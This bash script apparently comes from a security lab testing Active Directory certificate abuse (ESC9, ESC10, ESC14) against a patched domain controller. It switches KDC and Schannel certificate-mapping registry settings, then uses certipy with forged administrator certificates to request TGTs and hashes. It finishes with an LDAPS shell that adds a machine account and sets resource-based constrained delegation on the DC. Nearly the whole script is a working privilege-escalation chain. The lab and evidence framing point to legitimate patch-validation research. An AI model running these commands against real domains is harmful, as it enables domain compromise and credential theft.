#!/usr/bin/env bash
# scbe-matrix.sh - Wave 3 block 5, patched DC01 20348.707.
# For SCBE = absent, 0, 1, 2 (reg add + KDC restart each time):
#   - ESC9 certificate (SAN UPN administrator, no SID extension)  -> PKINIT
#   - ESC10 case 1 certificate (User template, SAN UPN administrator) -> PKINIT
#   - ESC14 X509:<SKI> strong mapping on bob for alice's forged cert -> PKINIT as bob
#   - ESC14 X509:<S> weak mapping on bob (fwd order) -> PKINIT as bob
# Then CMM=0x4 with SCBE=2 and the ESC10 case 2 LDAPS bind + set_rbcd.
# Everything lands in evidence/03-attacks/<item>/patched*.txt through the log.
set -uo pipefail
cd "$(dirname "$0")/.."
source ./00-lab-vars.sh
source ./w3e/lib.sh
LOG=../evidence/03-attacks/esc9/scbe-matrix-707.log
mkdir -p ../evidence/03-attacks/esc9
say() { printf '\n[%s] ==== %s ====\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOG"; }

set_scbe() {  # set_scbe absent|0|1|2
    local v="$1" cmd
    if [ "$v" = "absent" ]; then
        cmd="reg delete \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\Kdc\" /v StrongCertificateBindingEnforcement /f 2>nul & Restart-Service Kdc -Force"
    else
        cmd="reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\Kdc\" /v StrongCertificateBindingEnforcement /t REG_DWORD /d $v /f & Restart-Service Kdc -Force"
    fi
    timeout 200 "$VBM" guestcontrol ESC-DC01 run --exe 'C:\Windows\System32\cmd.exe' \
        --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 180000 \
        -- /c "$cmd & reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Services\\Kdc\" /v StrongCertificateBindingEnforcement" 2>&1 | tr -d '\r' | grep -E "StrongCertificate|SUCCESS|ERROR|错误" | tail -3
}

set_cmm() {
    local v="$1"
    timeout 200 "$VBM" guestcontrol ESC-DC01 run --exe 'C:\Windows\System32\cmd.exe' \
        --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 180000 \
        -- /c "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\Schannel\" /v CertificateMappingMethods /t REG_DWORD /d $v /f & reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\Schannel\" /v CertificateMappingMethods" 2>&1 | tr -d '\r' | grep -E "CertificateMappingMethods|SUCCESS|ERROR" | tail -3
}

kali() { ssh_kali "export PATH=\$HOME/.local/bin:\$PATH; $*"; }

for v in absent 0 1 2; do
    say "SCBE=$v"
    set_scbe "$v" | tee -a "$LOG"

    say "ESC9 certificate (no SID extension, SAN UPN administrator)"
    kali "cd /home/labuser/h19/esc9 && KRB5CCNAME=/tmp/m9-$v.ccache certipy auth -pfx esc9-administrator.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -domain lab.local 2>&1 | grep -E 'Got TGT|Got hash|KDC_|\\[-\\]' | head -4" | tee -a "$LOG"

    say "ESC10 case 1 certificate (User template, SAN UPN administrator)"
    kali "cd /home/labuser/h19/esc10 && KRB5CCNAME=/tmp/m10-$v.ccache certipy auth -pfx esc10c1-administrator.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -domain lab.local 2>&1 | grep -E 'Got TGT|Got hash|KDC_|\\[-\\]' | head -4" | tee -a "$LOG"

    say "ESC14 SKI mapping (strong) and SubjectOnly (weak) on bob, SCBE=$v"
    kali "cd /home/labuser/h19/esc14 && rm -f bob.ccache && python3 esc14.py alice-forged ski subjectonly 2>&1 | grep -E 'write:|Got TGT|Got hash|KDC_|\\[-\\]|summary|  (ski|subjectonly) '" | tee -a "$LOG"
done

say "ESC10 case 2 on 707: CMM=0x4, SCBE=2, LDAPS bind as DC01\$ then set_rbcd"
set_scbe 2 | tee -a "$LOG"
set_cmm 4 | tee -a "$LOG"
kali "cd /home/labuser/h19/esc10 && printf 'set_rbcd DC01\$ pwned707\$\nadd_computer pwned707 P@ssw0rd123\nset_rbcd DC01\$ pwned707\$\nwhoami\n' | timeout 150 certipy auth -pfx esc10c2-dc01.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell 2>&1 | tail -18" | tee -a "$LOG"

say "restore CMM to the branch default 0x18"
set_cmm 24 | tee -a "$LOG"
echo "RESULT: SCBE_MATRIX_DONE" | tee -a "$LOG"
